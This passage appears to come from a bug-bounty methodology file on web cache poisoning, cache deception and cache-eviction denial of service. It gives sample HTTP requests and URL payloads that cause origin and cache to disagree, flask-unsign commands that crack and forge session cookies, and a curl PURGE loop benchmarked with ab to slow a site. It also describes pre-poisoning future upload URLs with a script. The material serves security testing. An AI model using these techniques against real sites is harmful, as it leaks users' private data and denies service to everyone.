`HEAD`, `TRACE`, `PUT`, `DELETE`, and `POST` are worth testing. `HEAD` is especially attractive because some stacks reply `200 OK` with `Content-Length: 0`, effectively blanking the asset for everyone.

---

## Common cache poisoning-to-DoS primitives — Unkeyed Port

If the port in the `Host` header is reflected in the response but excluded from the cache key, it may be possible to poison a redirect to an unused port:

```http
GET /index.html HTTP/1.1
Host: redacted.com:1

HTTP/1.1 301 Moved Permanently
Location: https://redacted.com:1/en/index.html
X-Cache: miss
```

---

## Common cache poisoning-to-DoS primitives — Long Redirect DoS

If an unkeyed parameter is copied into a redirect target, you may be able to make the cache store a redirect that later resolves into `414 URI Too Large`, `431 Request Header Fields Too Large`, or another error on the follow-up request.

```http
GET /login?x=veryLongUrl HTTP/1.1
Host: www.cloudflare.com

HTTP/1.1 301 Moved Permanently
Location: /login/?x=veryLongUrl
CF-Cache-Status: HIT

GET /login/?x=veryLongUrl HTTP/1.1
Host: www.cloudflare.com

HTTP/1.1 414 Request-URI Too Large
CF-Cache-Status: MISS
```

---

## Common cache poisoning-to-DoS primitives — Host header case normalization

The `Host` header is case-insensitive, but some origins or routing layers still behave differently depending on casing. If the cache normalizes the host for the key while the origin uses the raw value, a mixed-case `Host` can poison the canonical cache bucket:

```http
GET /img.png HTTP/1.1
Host: Cdn.redacted.com

HTTP/1.1 404 Not Found
X-Cache: miss

Not Found
```

---

## Common cache poisoning-to-DoS primitives — Fat GET

Some caches/origins reject **`GET` with a body**, or the origin reads parameters from the body while the cache keys only on the URL. This can poison an error or unexpected response under the clean `GET` cache key.

```http
GET /index.html HTTP/2
Host: redacted.com
Content-Length: 3

xyz

HTTP/2 403 Forbidden
X-Cache: hit
```

---

## Normalization & Encodings

- **Purpose**: URL parsers in both cache and origin servers normalize URLs to extract paths for endpoint mapping and cache keys.
- **Process**: Identifies path delimiters, extracts and normalizes the path by decoding characters and removing dot-segments.

---

## Normalization & Encodings — **Encodings**

Different HTTP servers and proxies like Nginx, Node, and CloudFront decode delimiters differently, leading to inconsistencies across CDNs and origin servers that could be exploited. For example, if the web server perform this transformation `/myAccount%3Fparam` → `/myAccount?param` but the cache server keeps as key the path `/myAccount%3Fparam`, there is an inconsistency.

A way to check for these inconsistencies is to send requests URL encoding different chars after loading the path without any encoding and check if the encoded path response came from the cached response.

---

## Normalization & Encodings — Dot segment

Dot-segment normalization is another source of discrepancies. For `/static/../home/index` or `/aaa..\home/index`, one component may key the literal path while another resolves dot segments or backslashes. Compare a cache-busted baseline with the normalized and non-normalized variants, and use only non-sensitive test accounts because a successful cache-deception probe may publish a response.

---

## Static Resources

Many caches apply default or configured rules that make apparently static resources cacheable. Common classifiers include:

- **The extension**: By default, Cloudflare considers a documented list of extensions cacheable and does not cache HTML or JSON merely because of MIME type. Actual storage still depends on method, response code, cache-control, size, plan, and cache rules; “cacheable by extension” does not mean a response is always cached. The current default list includes: 7z, csv, gif, midi, png, tif, zip, avi, doc, gz, mkv, ppt, tiff, zst, avif, docx, ico, mp3, pptx, ttf, apk, dmg, iso, mp4, ps, webm, bin, ejs, jar, ogg, rar, webp, bmp, eot, jpg, otf, svg, woff, bz2, eps, jpeg, pdf, svgz, woff2, class, exe, js, pict, swf, xls, css, flac, mid, pls, tar, and xlsx.
  - A delimiter plus a static extension may store a dynamic response: the cache keys `/home$image.png`, while the origin treats `$image.png` as a delimiter/suffix and routes to `/home`.
- **Well-known static directories**: Custom cache rules often classify paths such as `/static`, `/assets`, `/wp-content`, `/media`, `/templates`, `/public`, or `/shared` as static. These are conventions, not universal cache behavior.
  - A delimiter, static directory, and encoded traversal can produce the same mismatch; for example, one component may key `/home/..%2fstatic/something` as `/static/something` while the origin responds with `/home`.
  - **Static dirs + dots**: A request to `/static/..%2Fhome` or to `/static/..%5Chome` might be cached as is but the response might be `/home`
- **Static files:** Cache rules may special-case files such as `/robots.txt`, `/favicon.ico`, or `/index.html`. A path such as `/home/..%2Frobots.txt` may therefore be keyed as `/robots.txt` while the origin responds with `/home`.

---

## The cache served an authenticated response to an unauthenticated request - and only to one User-Agent

An endpoint returned the caller's account data (phone number, e-mail) and required an access token. The tester noticed the requests carried no interesting header, and the endpoint answered identically no matter which token was used - and when the request was sent from a different browser (Firefox instead of Chrome) it answered that a token was needed. The difference is the cache: the CDN had a cached copy of an authenticated response, and its cache key included the User-Agent, so the cached entry was served to Chrome requests without a token while Firefox missed the entry. The lesson: whenever a response contains personal data, send it once with and once without authentication, from two different user agents and two different networks - a difference in the answer is a cache-key problem, and the cached copy is the finding.

> Source: https://systemweakness.com/how-to-find-server-security-misconfiguration-leak-data-users-f7a43c008e33

---

## Flask session-cookie cache exposure (CVE-2023-30861 conditions) + weak-secret recovery

Flask >=2.3.0 <2.3.2 (and <2.2.5) only sets Vary: Cookie when the session is accessed/modified, not when it is merely refreshed - so behind a cache proxy that keeps cookie-bearing responses an authenticated page can be cached and served to other clients when: session.permanent=True, the request never touches the session, SESSION_REFRESH_EACH_REQUEST is enabled (default), and the app sets no Cache-Control. For weak Flask secret keys: recover the key with flask-unsign (--unsign --server 'http://target/' --wordlist wordlist.txt) and forge cookies with flask_session_cookie_manager encode -s <secret> -t "{'very_auth':'admin'}".

> Source: https://medium.com/@morganbinbash/-25027f11f71e

---

## Web cache poisoning and deception technique compilation

Map the cache key first (which headers/params/methods are keyed), then: HTTP Header Oversize (HHO) - header bigger than the origin accepts but smaller than the cache accepts, caching the origin's 400 for the clean request; HTTP Meta Character (HMC) - header containing \n/\r after bypassing cache validation; HTTP Method Override (HMO) - X-HTTP-Method-Override/X-HTTP-Method/X-Method-Override: POST on a GET endpoint caches the error/alternate response; unkeyed Host PORT - Host: redacted.com:1 reflected in Location without being keyed; unkeyed query string - long ?x=... not in the key; unkeyed header - e.g. X-Amz-Website-Location-Redirect triggering a 403 on all static pages; Host-header case manipulation (some servers lowercase the host); plus cache deception variants (/prefix/home.aspx style paths cached per-user) and chaining poison payloads (XSS in unkeyed reflected values).

> Source: https://anasbetis023.medium.com/dont-trust-the-cache-exposing-web-cache-poisoning-and-deception-vulnerabilities-3a829f221f52

---

## Unauthenticated PURGE method check - one curl detects an open cache-purge endpoint

Send `curl -X PURGE https://target/ -v` - a response like {"status":"ok","id":"..."} means the Varnish-style cache purge is unauthenticated: anyone can flush cached content at will, forcing the origin to regenerate every page (DoS amplification), degrading performance, and enabling timed re-poisoning of the repopulated entries. There is a nuclei template for the sweep (unauthenticated-varnish-cache-purge.yaml by 0xelkomy); real-report reference: HackerOne report 1994585. Test PURGE (plus BAN and other purge-style methods) on every host fronted by a cache/CDN layer where headers suggest Varnish or similar.

> Source: https://00x.medium.com/unauthenticated-cache-purging-vulnerability-29f2641fcbb8

---

## Unauthenticated Varnish PURGE - cache-eviction DoS with benchmarked impact

On any Varnish-fronted host, send `curl -X PURGE https://target/` - a missing/misconfigured purge ACL lets ANYONE evict the full cache (response: {"status":"ok","id":"..."}). Prove impact with a benchmark, not adjectives: loop the purge (e.g. 50 parallel curls in background), then `ab -n 100 -c 10 https://target/` - on this VDP target (academy subdomain) the site fell from cached speed to 15.24 req/sec, 655 ms mean per request, 99% of requests over 3 seconds, with the backend now serving every response. Impact framing for triage: backend CPU/memory/DB load, latency for all users, DoS-at-scale from an automated purge loop, and inflated infrastructure costs. Varnish also honors the BAN method - try both verbs. Cache-eviction DoS is the quiet sibling of cache poisoning: no poison payload needed when unauthenticated eviction itself starves the origin.

> Source: https://medium.com/@cx780496/unauthenticated-purge-on-varnish-my-first-valid-bug-62a359ad711b

---

## Strip embedded org/user IDs from the path - the redirect reveals the ID-less session-bound endpoint that WCD can cache

When org-scoped URLs embed the ID (/app/<Org-ID>/Projects) and the obvious API endpoints come back CF-Cache: DYNAMIC, DELETE the ID segment from the path: /app/projects - the server 302-redirects you to your own org-scoped URL, and the pre-redirect response is a 200 from the ID-LESS endpoint carrying your org's full data (billing, org name/handle, email, CSRF token, project list). That session-relative endpoint is the cacheable one: replay it with the static-extension suffix (/app/projects.css or the extension observed caching elsewhere) and the CDN caches the victim's full org+personal payload - one victim click on the crafted link, then the attacker fetches the same path. (Duplicate finding on this target, but the ID-stripping-via-redirect discovery generalizes: session-bound endpoints hide behind ID-bearing paths, and the redirect exposes their canonical, cache-deception-vulnerable form.)

> Source: https://medium.com/@0xMado-1Tap/just-one-click-to-leak-all-victim-information-54599e3b6268

---

## When path-suffix WCD is WAF-blocked, put the static extension in a PARAMETER VALUE - the cache can match the extension anywhere in the URL

Web cache deception escalation when the obvious path suffixes get blocked: first confirm caching exists at all (a static-looking CSS request on the contact page was publicly cached; a parameter suffixed with /x.css eventually cached). When appending /foo.css to the PATH on the profile endpoint is blocked by the WAF, move the suffix into a query parameter VALUE: ?dfds=43534y534;exploit.css - the origin ignores the unknown parameter and serves the authenticated profile page, while the cache rule matches the .css extension anywhere in the full URL (including the query string) and stores the PII-bearing response. Placement variants for the same trick: path parameter (/account.php/style.css), %0A, %3B, %23, %3F before the extension - and now the param-value position. Diagnostic tell that started this hunt: a dynamic page loading unusually FAST compared to siblings = it is already being cached; chase which URL shape the cache rule keys on.

> Source: https://medium.com/@Xt3sY/path-confusion-the-subtle-trick-that-fooled-the-cache-ebcfd1826923

---

## Pre-poison cache 404s for FUTURE resources when the namespace is predictable (timestamp-named uploads)

A university platform (course/certificate/badge site, WordPress uploads path) saved profile pictures at `/wp-content/uploads/{unix_timestamp}.png` and served every response for those URLs - including 404s - with `Cache-Control: max-age=14400`. Because the namespace is PREDICTABLE, an attacker pre-requests URLs for FUTURE timestamps (lightweight HEAD requests to `/wp-content/uploads/<future_ts>.png`); the server caches each 404 for 4 hours. When a user later uploads a picture, the server saves it under that exact (now-current) timestamp - and every viewer receives the pre-cached 404: the profile picture is invisible for up to 4 hours. A continuous script walking increasing future timestamps denies the feature for all concurrent uploaders. Distinct from the classic error-caching CPDoS (poisoning an EXISTING url via cache-accepted/origin-rejected headers, see the GET-with-body tip in this file): here you poison URLs that do not exist YET, weaponizing the collision between predictable resource naming and error-response caching. Battery: (1) upload a file and read its generated public URL - is the name derived from a PREDICTABLE value (unix timestamp, sequential counter, date-based name, user-ID-derived hash)? (2) check the Cache-Control policy on BOTH 200 and 404 responses for that URL pattern; (3) if errors are cached and names are guessable, pre-request the next N future names and verify a fresh upload lands on a poisoned URL (use two of your own accounts to prove it safely); (4) impact framing: denial of a core feature (profile pictures, badges, certificates, attachments) for every user uploading during the window - report as cache-poisoning DoS, not merely '404 responses are cached'.

> Source: https://exploit5lovers.medium.com/interesting-profile-pictures-cp-dos-5e233f3b13aa
